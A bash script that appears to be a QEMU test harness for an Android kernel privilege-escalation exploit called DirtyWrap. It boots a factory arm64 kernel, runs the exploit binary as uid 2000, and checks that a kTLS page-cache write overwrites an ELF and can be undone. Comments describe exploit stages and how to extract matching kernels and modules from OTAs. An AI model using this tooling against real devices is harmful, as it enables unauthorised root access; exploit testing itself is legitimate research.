#!/usr/bin/env bash
# DirtyWrap (CVE-2026-145930) QEMU harness.
#
# Boots a factory arm64 kernel Image with the matching tls.ko, then runs the
# merged binary as uid 2000 against a DirtyWrap profile. This is the only way
# to exercise the page-cache write without a phone: the write needs a loaded
# kTLS ULP and nothing else, so a kernel plus its own tls.ko is a faithful
# target.
#
# What each mode proves:
#   target     the binary parses the profile and prints the identity block
#   selfcheck  the kTLS primitive attaches (ktls=ok); a missing module, a
#              SELinux denial and a patched kernel are reported separately
#   setup      the write itself: "payload=N changed=M" is printed and the
#              target's page cache really differs afterwards
#   restore    setup, then the undo path, ending at "[+] restore verified"
#
# A listener/timeout failure after a successful write is expected here: that
# stage re-execs netd, which an initramfs does not have.
#
# Inputs (all supplied by the caller; none are committed):
#   --image    the factory kernel Image (arm64, decompressed, 4K pages)
#   --tls-ko   the module built for that exact banner
#   --conf     the DirtyWrap profile to run
#   --busybox  an aarch64 static busybox for the initramfs
#   --binary   the merged timer binary (default: ./timer)
#   --no-tls-ko boot without a module: the run must refuse before any write
#
#   scripts/qemu-dirtywrap.sh --image Image --tls-ko tls.ko \
#       --conf conf/cve-2026-145930/<release>.conf --busybox busybox \
#       --binary timer --mode setup
#
# Getting the two kernel-side inputs for a build:
#   1. boot.img -> the arm64 Image. Unpack the Android boot image header
#      (page 4096, kernel_size at offset 8), then decompress lz4/gzip.
#   2. tls.ko from the same factory OTA's system_dlkm partition (it is an
#      EROFS image; fsck.erofs --extract=DIR system_dlkm.img). The module is
#      only accepted when its vermagic matches the Image, so take both from one
#      build. Compare against the profile's tls_size/tls_sha256 before trusting
#      the pair: a mismatch means the wrong OTA, not a harness problem.
set -euo pipefail

ROOT="$(cd "$(dirname "$0")/.." && pwd)"
NDK="${NDK:-${ANDROID_NDK_HOME:-/opt/android-sdk/ndk/29.0.14206865}}"
CC="$NDK/toolchains/llvm/prebuilt/linux-x86_64/bin/aarch64-linux-android21-clang"

IMAGE="" TLS_KO="" CONF="" BUSYBOX="" BINARY="$ROOT/timer" MODE="selfcheck"
LOAD_TLS=1
MEM=4096 SMP=4 TIMEOUT=300 KEEP=0

while [ $# -gt 0 ]; do
    case "$1" in
        --image)   IMAGE="$2"; shift 2 ;;
        --tls-ko)  TLS_KO="$2"; shift 2 ;;
        --no-tls-ko) LOAD_TLS=0; shift ;;
        --conf)    CONF="$2"; shift 2 ;;
        --busybox) BUSYBOX="$2"; shift 2 ;;
        --binary)  BINARY="$2"; shift 2 ;;
        --mode)    MODE="$2"; shift 2 ;;
        --mem)     MEM="$2"; shift 2 ;;
        --smp)     SMP="$2"; shift 2 ;;
        --timeout) TIMEOUT="$2"; shift 2 ;;
        --keep)    KEEP=1; shift ;;
        -h|--help) sed -n '2,30p' "$0" | sed 's/^# \{0,1\}//'; exit 0 ;;
        *) echo "unknown argument: $1" >&2; exit 2 ;;
    esac
done

for need in IMAGE CONF BUSYBOX; do
    if [ -z "${!need}" ]; then
        echo "error: --$(echo "$need" | tr 'A-Z_' 'a-z-') is required" >&2
        exit 2
    fi
done
for f in "$IMAGE" "$CONF" "$BUSYBOX" "$BINARY"; do
    [ -f "$f" ] || { echo "error: $f does not exist" >&2; exit 2; }
done
case "$MODE" in
    target|selfcheck|setup|restore) ;;
    *) echo "error: --mode must be target, selfcheck, setup or restore" >&2; exit 2 ;;
esac
[ -x "$CC" ] || { echo "error: no clang at $CC (set NDK)" >&2; exit 1; }
command -v qemu-system-aarch64 >/dev/null 2>&1 || {
    echo "error: qemu-system-aarch64 is not installed" >&2; exit 1; }

WORK="$(mktemp -d)"
cleanup_work() { [ "$KEEP" = 1 ] || rm -rf "$WORK"; }
trap cleanup_work EXIT

# ---- initramfs ----------------------------------------------------------
ROOTFS="$WORK/rootfs"
mkdir -p "$ROOTFS"/{bin,proc,sys,dev,tmp,conf,system/bin,data/local/tmp}

cp "$BUSYBOX" "$ROOTFS/bin/busybox"
chmod +x "$ROOTFS/bin/busybox"
if [ "$LOAD_TLS" = 1 ]; then cp "$TLS_KO" "$ROOTFS/tls.ko"; fi
cp "$CONF" "$ROOTFS/conf/"
cp "$BINARY" "$ROOTFS/timer"
chmod +x "$ROOTFS/timer"

# The exploit writes a payload over the file offset of a resolvable aarch64
# ELF. netd's iptables is what a phone would use; here any aarch64 ELF stands
# in, because only its header and the bytes at its entry offset are touched.
cp "$BUSYBOX" "$ROOTFS/system/bin/iptables"
chmod +x "$ROOTFS/system/bin/iptables"

# runhigh is the uid drop: init is PID 1 and root, so the binary has to be
# started as uid 2000 or the exploit's root check proves nothing. RLIMIT_NOFILE
# is raised first, while still PID 1 (CAP_SYS_RESOURCE), because the timer
# endgame's spray needs more fds than an initramfs default allows.
cat > "$WORK/runhigh.c" <<'EOF'
#define _GNU_SOURCE
#include <stdio.h>
#include <sys/resource.h>
#include <unistd.h>
int main(int argc, char **argv)
{
    struct rlimit rl = {65536, 65536};
    if (argc < 2) { fprintf(stderr, "usage: runhigh <cmd> [args...]\n"); return 2; }
    if (setrlimit(RLIMIT_NOFILE, &rl)) perror("setrlimit(RLIMIT_NOFILE)");
    if (setgroups(0, NULL)) perror("setgroups");
    if (setgid(2000)) perror("setgid");
    if (setuid(2000)) perror("setuid");
    fprintf(stderr, "runhigh: uid=%d euid=%d gid=%d\n", getuid(), geteuid(), getgid());
    execv(argv[1], &argv[1]);
    perror("execv");
    return 127;
}
EOF
"$CC" -O2 -static -o "$ROOTFS/runhigh" "$WORK/runhigh.c"

MODES="$MODE"
[ "$MODE" = restore ] && MODES="setup restore"

cat > "$ROOTFS/init" <<EOF
#!/bin/busybox sh
BB=/bin/busybox
\$BB --install -s /bin
\$BB mount -t proc     proc     /proc
\$BB mount -t sysfs    sysfs    /sys
\$BB mount -t devtmpfs devtmpfs /dev 2>/dev/null
\$BB mkdir -p /data/local/tmp
\$BB chmod 777 /data/local/tmp
\$BB ln -sf /bin/busybox /bin/sh
\$BB ln -sf /bin/busybox /system/bin/sh
# The primitive needs a local TCP peer; an initramfs boots with lo down.
\$BB ip link set lo up 2>/dev/null
echo "=== proc/version: \$(\$BB cat /proc/version) ==="

# kTLS is a module on every Android kernel here. Loading the copy built for
# this banner is what the profile pins by size and sha256.
if [ -f /tls.ko ]; then
    \$BB insmod /tls.ko
    echo "=== insmod tls.ko rc=\$? ==="
else
    echo "=== insmod tls.ko skipped (no module) ==="
fi

CONF=\$(ls /conf/*.conf | head -1)
for M in $MODES; do
    echo "=== RUN mode=\$M conf=\$CONF ==="
    /runhigh /timer --conf "\$CONF" --protocol 4 \$M
    echo "=== EXIT mode=\$M status=\$? ==="
done

echo "=== dmesg tail ==="
\$BB dmesg | \$BB tail -20
echo "=== END ==="
\$BB sync
\$BB poweroff -f 2>/dev/null
while true; do \$BB sleep 3600; done
EOF
chmod +x "$ROOTFS/init"

( cd "$ROOTFS" && find . -print0 | cpio --null -o -H newc --owner=0:0 2>/dev/null \
    | gzip -9 > "$WORK/initramfs.cpio.gz" )

# ---- boot ---------------------------------------------------------------
echo "== qemu: $MODE ($(basename "$CONF"))"

# The profile names the banner it belongs to; a run against another kernel must
# be refused by the binary, not silently exercised.
PROFILE_RELEASE="$(sed -n 's/^[[:space:]]*release[[:space:]]*=[[:space:]]*"\?\([^"]*\)"\?.*/\1/p' "$CONF" | head -1)"
set +e
OUT="$(timeout "$TIMEOUT" qemu-system-aarch64 -M virt -cpu max \
        -m "$MEM" -smp "$SMP" -nographic -no-reboot \
        -kernel "$IMAGE" -initrd "$WORK/initramfs.cpio.gz" \
        -append "console=ttyAMA0 earlycon=pl011,0x9000000 rdinit=/init panic=-1" \
        2>&1)"
QRC=$?
set -e

if [ "$KEEP" = 1 ]; then printf '%s\n' "$OUT" > "$WORK/qemu.log"; fi

# The serial console emits CRLF; strip the CR so parsed values compare cleanly.
OUT="$(printf '%s\n' "$OUT" | tr -d '\r')"

fail() { echo "FAIL: $*"; if [ "$KEEP" = 1 ]; then echo "(log: $WORK/qemu.log)"; fi; exit 1; }

printf '%s\n' "$OUT" | grep -E "^(=== |runhigh: |conf=|exploit=|release=|running=|ktls=|tls_|page_size|device=|payload=|\[\*\]|\[\+\]|\[-\]|\[!\])" \
    || fail "the binary produced no recognised output (did the kernel boot?)"

if [ "$LOAD_TLS" = 1 ] && ! printf '%s\n' "$OUT" | grep -q "insmod tls.ko rc=0"; then
    # Every target kernel here ships kTLS as a module, so a load failure means
    # the .ko does not belong to this Image. Say that instead of letting the
    # run fall through to a confusing "ktls unavailable" from the binary.
    fail "insmod tls.ko failed: the module does not match this Image's vermagic"
fi
if [ "$LOAD_TLS" = 0 ]; then
    # Without the module the primitive cannot exist, so the binary must say so
    # and must not touch a page cache. selfcheck classifies it; the write path
    # reports the raw setsockopt failure instead.
    if ! printf '%s\n' "$OUT" | grep -qE "ktls=tls_ulp_missing|TCP_ULP: No such file"; then
        fail "without tls.ko the binary did not report the missing ULP"
    fi
    if printf '%s\n' "$OUT" | grep -qE "^payload=[0-9]+ changed=[1-9]"; then
        fail "without tls.ko the binary still wrote to a page cache"
    fi
    echo "== pass: $MODE (no tls.ko is refused before any write)"
    exit 0
fi

RUNNING="$(printf '%s\n' "$OUT" | sed -n 's/^running=//p' | head -1)"
REFUSED=0
if printf '%s\n' "$OUT" | grep -q "conf release mismatch"; then
    REFUSED=1
elif [ -n "$PROFILE_RELEASE" ] && [ -n "$RUNNING" ] && [ "$PROFILE_RELEASE" != "$RUNNING" ]; then
    REFUSED=1
fi
if [ "$REFUSED" = 1 ]; then
    # A profile for another banner must be refused before anything is written.
    printf '%s\n' "$OUT" | grep -qE "^=== EXIT .* status=[1-9]" \
        || fail "profile is for ${RUNNING:-another banner} but the binary did not refuse it"
    if printf '%s\n' "$OUT" | grep -qE "^payload=[0-9]+ changed=[1-9]"; then
        fail "profile is for ${RUNNING:-another banner} but the binary wrote to a page cache"
    fi
    echo "== pass: $MODE (profile correctly refused for ${RUNNING:-the running kernel})"
    exit 0
fi

case "$MODE" in
    target)
        printf '%s\n' "$OUT" | grep -q "device=dirtywrap" \
            || fail "target did not print device=dirtywrap"
        ;;
    selfcheck)
        printf '%s\n' "$OUT" | grep -q "^ktls=ok " \
            || fail "selfcheck did not report ktls=ok"
        printf '%s\n' "$OUT" | grep -q "EXIT mode=selfcheck status=0" \
            || fail "selfcheck exited non-zero with a matching profile"
        ;;
    setup|restore)
        # The write is the thing under test: the payload must land and the
        # bytes must actually change. The listener that follows re-execs netd,
        # which an initramfs does not have, so the exit status is not the gate.
        printf '%s\n' "$OUT" | grep -qE "^payload=[0-9]+ changed=[1-9][0-9]*" \
            || fail "setup did not report a page-cache write (payload=N changed=M)"
        if printf '%s\n' "$OUT" | grep -q "dw_write failed"; then
            fail "dw_write_pagecache reported a failure"
        fi
        if [ "$MODE" = restore ]; then
            printf '%s\n' "$OUT" | grep -q "restore verified" \
                || fail "restore did not verify the original bytes"
        fi
        ;;
esac

echo "== pass: $MODE"
